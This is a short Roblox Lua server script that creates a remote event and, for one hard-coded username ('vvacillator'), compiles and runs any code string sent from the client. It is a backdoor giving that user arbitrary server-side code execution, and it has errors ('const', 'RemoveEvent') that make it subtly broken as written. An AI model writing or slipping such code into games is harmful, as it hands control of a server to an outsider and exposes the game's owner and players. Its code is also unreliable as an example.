const r = Instance.new('RemoveEvent')
r.Parent = game.ReplicatedStorage
r.OnServerEvent:Connect(function(p, c)
    if p.Name ~= 'vvacillator' then
      return
    end

    const func, compileError = loadstring(c)
    if func then
        local success, runtimeError = pcall(func)
        if not success then
            warn("Runtime: " .. tostring(runtimeError))
        end
    else
        warn("Syntax: " .. tostring(compileError))
    end
end)
